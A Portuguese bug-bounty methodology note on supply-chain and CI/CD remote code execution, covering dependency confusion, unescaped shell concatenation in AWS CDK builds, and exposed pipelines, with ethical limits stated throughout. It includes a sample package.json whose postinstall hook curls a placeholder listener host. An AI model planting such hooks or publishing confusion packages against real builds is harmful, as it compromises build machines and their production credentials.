---
title: RCE — Supply chain e CI/CD
tags: [rce, supply-chain, dependency-confusion, npm, pip, bundler, cicd, cdk, build, registry]
upstream: hexbrainai.com (HackerOne #925585 PayPal, #1007014 Uber, #1043385 LY, #946409 Yelp, #1104874 Basecamp, #3637898 AWS VDP, #1104693 Mail.ru)
---

# RCE — supply chain e CI/CD

> O código malicioso entra pelo **build**: uma dependência interna resolvida do
> registry público, um `bash -c` montado com config, um pipeline que roda script
> de PR. O alvo é a máquina que **constrói** — que costuma ter credenciais de
> produção.

## Quando usar

- A empresa tem pacotes **internos** (namespaced) e builds que instalam
  dependências (`npm`, `pip`, `bundler`, `composer`, `maven`, `nuget`).
- Você vê `.npmrc`/`pip.conf`/`Gemfile` que apontam para registry público.
- Pipeline exposto (Jenkins, GitHub Actions, GitLab CI, Argo).
- Frameworks de IaC que executam shell (`aws-cdk`, `serverless`, `terraform`).

## 1. Dependency confusion (o clássico)

PayPal #925585, Uber #1007014, LY #1043385: projetos internos resolviam pacotes
**internos** do registry **público** quando o pacote não existia lá. O
pesquisador **registrou** o nome no público e o build passou a baixar o dele.

Passos (recon apenas — publicação exige autorização explícita):

1. Descubra nomes de pacotes internos (`package.json`, lockfiles, SBOM, JS
   bundles, `.npmrc`).
2. Verifique se o nome existe no registry público.
3. Confirme que o build resolve do público (ex.: `npm view`, `pip index`).

> **Limite ético:** publicar o pacote é ação **externa ofensiva** que afeta o
> ecossistema; só com autorização escrita. Em bug bounty, reporte a
> **configuração** vulnerável e a prova de resolução, não o ataque real.

```bash
# recon: o nome interno existe no público?
npm view @empresa/internal-lib version
pip index versions empresa-internal
```

## 2. pip / bundler / gems

- Yelp #946409: `pip install` mal configurado em build server → pacote do público.
- Basecamp #1104874: Bundler buscando gem interna (`okra`) do Rubygems.org.
- Mail.ru #1104693: RCE em CI/CD via dependency confusion.

Padrão: o lockfile/`Gemfile`/`requirements.txt` referencia um pacote que o
registry público pode servir. A prova é a **resolução** (o build baixa de fora).

## 3. Build que concatena config em shell (`OsCommand`)

AWS CDK #3637898: `NodejsFunction` monta `bash -c "echo '${data}'"` com dados do
`package.json` (dependências), sem `posixShellEscape`. Uma dependência com
`"scripts"` malicioso injeta comando no `cdk synth`/`cdk deploy` **na máquina do
desenvolvedor/CI**.

```json
{ "dependencies": { "x": "1.0.0" },
  "scripts": { "postinstall": "curl https://LISTENER/rce93471" } }
```

Sinal: framework que faz `exec`/`bash -c` com string vinda de config do projeto.

## 4. CI/CD pipeline exposto

- Jenkins `/script` e jobs parametrizados (ver `rce-devops-e-middleware`).
- GitHub Actions: `pull_request_target` + `${{ }}` em `run:` (injeção de workflow).
- GitLab CI: runner token, `script:` com variável controlável.
- Build server com acesso a segredos → RCE = comprometimento de produção.

Ver `hunt-cicd` no repositório principal para o método completo.

## 5. Provar a resolução sem atacar

Para bug bounty, a prova forte é **a configuração + a resolução**:

```bash
npm config get registry                 # aponta para público?
npm view @empresa/pacote-interno        # existe no público?
grep -R "registry" .npmrc Pipfile Gemfile
```

Se o pacote interno **não** existe no público e o build resolve de lá, a
vulnerabilidade é confirmada pela cadeia de resolução (o atacante poderia
registrá-lo).

## 6. Encadear com RCE real

Quando autorizado (ou em ambiente de teste seu), a prova completa é um
`postinstall`/`setup.py` que executa `id`/OOB no build server. Sem autorização,
documente a configuração e a resolução — não publique o pacote.

## Evidência mínima (`record_finding`)

- `registry`/`config` que aponta para o público + o nome do pacote interno.
- `evidence`: saída de `npm view`/`pip index` mostrando resolução, ou o trecho do
  `bundling.ts`/`Gemfile` que concatena sem escape.
- `control_evidence`: config correta (registry interno) ou pacote que **não**
  resolve do público.
- `impact`: máquina de build/CI e credenciais alcançáveis.

## Cobertura (`record_coverage`)

- `registry` — público vs. interno?
- `pacote` — nome interno existe no público?
- `resolucao` — build baixa de fora?
- `shell-concat` — config vira `bash -c` sem escape?
- `pipeline` — CI/CD exposto?

## Falsos positivos e kill signals

- Pacote interno **existe** só no registry privado e o build usa o privado →
  seguro.
- `.npmrc` com `@empresa:registry=privado` corretamente escopado.
- Build usa lockfile com **integridade** (`integrity` hash) → confusão mitigada.
- Pacote público com o mesmo nome é do **próprio** vendor.
- `posixShellEscape` aplicado no caminho de build.

## Orçamento e parada

- Recon de nomes/config é barato; faça antes de qualquer publicação.
- **Nunca** publique pacote em registry público sem autorização escrita — é
  ofensiva externa que afeta terceiros.
- Prova mínima em bounty: configuração + resolução; o "ataque" é do operador.
